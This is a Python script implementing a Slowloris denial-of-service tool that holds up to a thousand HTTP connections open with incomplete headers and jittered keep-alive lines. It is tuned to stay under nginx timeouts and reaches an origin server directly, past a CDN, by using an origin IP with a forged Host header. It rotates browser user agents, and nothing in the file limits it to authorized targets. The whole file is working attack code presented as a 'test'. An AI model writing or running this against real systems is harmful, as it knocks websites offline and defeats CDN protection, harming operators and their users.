#!/usr/bin/env python3
"""Slowloris connection-exhaustion test — direct-to-origin edition.

Key changes vs. the previous version:
- --host + --host-header let you hit an origin IP while presenting the
  correct Host header, which is how you bypass a CDN edge and reach the
  real backend.
- Aggressive keep-alive interval (default 4 s, below nginx's 60 s
  client_header_timeout) with jitter so the server never fires its read
  timeout while the connection slot stays pinned.
- Faster reconnect (0.3 s) so the pool refills immediately when the
  server does close something.

If the target is behind a CDN, this tool will show active connections
but the origin sees none. Resolve the origin IP first.
"""
import argparse, asyncio, errno, random, signal, ssl, sys, time
from collections import Counter
from urllib.parse import urlparse

UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
]
LANG = ["en-US,en;q=0.9", "fa-IR,fa;q=0.9,en;q=0.5", "de-DE,de;q=0.8"]


class Cfg:
    def __init__(self, a):
        self.host = a.host
        self.port = a.port
        self.path = a.path
        self.host_header = a.host_header or a.host
        self.connections = a.connections
        self.interval = a.interval
        self.reconnect_delay = a.reconnect_delay
        self.ramp = a.ramp
        self.tls = a.tls
        self.connect_timeout = a.connect_timeout
        self.max_runtime = a.max_runtime
        self.stats_every = a.stats_every


class Stats:
    def __init__(self):
        self.active = self.peak = self.opened = self.reconnects = 0
        self.fail = Counter()
        self.server_closed = self.client_closed = 0
        self.responses = Counter()

    def open_ok(self):
        self.opened += 1
        self.active += 1
        self.peak = max(self.peak, self.active)

    def open_fail(self, e):
        key = errno.errorcode.get(e.errno, type(e).__name__) if isinstance(e, OSError) else type(e).__name__
        self.fail[key] += 1

    def close_server(self):
        self.active -= 1
        self.server_closed += 1

    def close_client(self):
        self.active -= 1
        self.client_closed += 1


async def connect(cfg):
    if cfg.tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return await asyncio.wait_for(
            asyncio.open_connection(cfg.host, cfg.port, ssl=ctx),
            cfg.connect_timeout,
        )
    return await asyncio.wait_for(
        asyncio.open_connection(cfg.host, cfg.port), cfg.connect_timeout
    )


def partial_request(cfg):
    # No terminating \r\n\r\n — the request stays "headers in progress".
    lines = [
        f"GET {cfg.path} HTTP/1.1",
        f"Host: {cfg.host_header}",
        f"User-Agent: {random.choice(UA)}",
        f"Accept-Language: {random.choice(LANG)}",
    ]
    return ("\r\n".join(lines) + "\r\n").encode()


def keepalive_line():
    return f"X-{random.randrange(16**6):06x}: {random.randrange(16**8):08x}\r\n".encode()


async def hold(reader, writer, cfg, stats, stop):
    try:
        writer.write(partial_request(cfg))
        await writer.drain()
    except (ConnectionError, OSError):
        return "server"

    while not stop.is_set():
        jitter = cfg.interval * (0.7 + random.random() * 0.6)
        deadline = time.monotonic() + jitter
        hit = False
        while not stop.is_set() and time.monotonic() < deadline:
            try:
                data = await asyncio.wait_for(reader.read(1), timeout=0.4)
            except asyncio.TimeoutError:
                continue
            except (ConnectionError, OSError):
                return "server"
            if data == b"":
                return "server"
            hit = True
            break
        if stop.is_set():
            return "client"
        if not hit:
            try:
                writer.write(keepalive_line())
                await writer.drain()
            except (ConnectionError, OSError):
                return "server"
        else:
            try:
                rest = await asyncio.wait_for(reader.readline(), timeout=1.0)
                status = int((data + rest).decode("ascii", "ignore").split(" ")[1])
                stats.responses[status] += 1
            except Exception:
                stats.responses[0] += 1
            return "server"
    return "client"


async def worker(idx, total, cfg, stats, stop, sem):
    if cfg.ramp > 0:
        try:
            await asyncio.wait_for(stop.wait(), timeout=idx * cfg.ramp / total)
            return
        except asyncio.TimeoutError:
            pass
    had = False
    async with sem:
        while not stop.is_set():
            try:
                reader, writer = await connect(cfg)
            except (OSError, asyncio.TimeoutError) as e:
                stats.open_fail(e)
                try:
                    await asyncio.wait_for(stop.wait(), cfg.reconnect_delay)
                except asyncio.TimeoutError:
                    pass
                continue
            if had:
                stats.reconnects += 1
            had = True
            stats.open_ok()
            reason = "client"
            try:
                reason = await hold(reader, writer, cfg, stats, stop)
            except (ConnectionError, OSError):
                reason = "server"
            except asyncio.CancelledError:
                reason = "client"
                raise
            finally:
                (stats.close_server if reason == "server" else stats.close_client)()
                try:
                    writer.close()
                except (ConnectionError, OSError):
                    pass
                try:
                    await asyncio.wait_for(writer.wait_closed(), timeout=1.0)
                except Exception:
                    pass
            if stop.is_set():
                break
            try:
                await asyncio.wait_for(stop.wait(), cfg.reconnect_delay)
            except asyncio.TimeoutError:
                pass


async def reporter(cfg, stats, stop):
    while not stop.is_set():
        try:
            await asyncio.wait_for(stop.wait(), cfg.stats_every)
            return
        except asyncio.TimeoutError:
            pass
        print(
            f"active={stats.active}/{cfg.connections} opened={stats.opened} "
            f"reconn={stats.reconnects} server_closed={stats.server_closed} "
            f"resp={sum(stats.responses.values())}",
            flush=True,
        )


def summary(cfg, stats, elapsed):
    print("\n=== slowloris direct-to-origin summary ===")
    print(f"duration: {elapsed:.1f}s   peak: {stats.peak}/{cfg.connections}")
    print(f"opened: {stats.opened}   reconnects: {stats.reconnects}")
    if stats.fail:
        print("failed opens:", ", ".join(f"{k}={v}" for k, v in stats.fail.most_common()))
    print(f"closed by server: {stats.server_closed}   closed by client: {stats.client_closed}")
    if stats.responses:
        print("responses:", ", ".join(f"{k}={v}" for k, v in stats.responses.most_common()))


def main(argv):
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("--url")
    p.add_argument("--host")
    p.add_argument("--host-header")
    p.add_argument("--port", type=int)
    p.add_argument("--path", default="/")
    p.add_argument("--connections", type=int, default=1000)
    p.add_argument("--interval", type=float, default=4.0)
    p.add_argument("--reconnect-delay", type=float, default=0.3)
    p.add_argument("--ramp", type=float, default=10.0)
    p.add_argument("--tls", action="store_true")
    p.add_argument("--connect-timeout", type=float, default=5.0)
    p.add_argument("--max-runtime", type=float, default=0.0)
    p.add_argument("--stats-every", type=float, default=5.0)
    a = p.parse_args(argv)

    if a.url:
        u = urlparse(a.url)
        a.host = a.host or u.hostname
        a.port = a.port or (u.port or (443 if u.scheme == "https" else 80))
        a.tls = a.tls or u.scheme == "https"
        a.path = u.path or "/"
    if not a.host:
        print("--url or --host required", file=sys.stderr); return 2

    cfg = Cfg(a)
    stats = Stats()

    async def run():
        stop = asyncio.Event()
        loop = asyncio.get_running_loop()
        for s in (signal.SIGINT, signal.SIGTERM):
            try:
                loop.add_signal_handler(s, stop.set)
            except NotImplementedError:
                pass
        sem = asyncio.Semaphore(cfg.connections)
        workers = [
            asyncio.create_task(worker(i, cfg.connections, cfg, stats, stop, sem))
            for i in range(cfg.connections)
        ]
        rep = asyncio.create_task(reporter(cfg, stats, stop))
        t0 = time.monotonic()
        tasks = workers + [rep]
        while not stop.is_set():
            await asyncio.sleep(0.2)
            if cfg.max_runtime > 0 and time.monotonic() - t0 >= cfg.max_runtime:
                stop.set()
                break
        done, pending = await asyncio.wait(tasks, timeout=5.0)
        for t in pending:
            t.cancel()
        await asyncio.gather(*pending, return_exceptions=True)
        summary(cfg, stats, time.monotonic() - t0)

    asyncio.run(run())


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))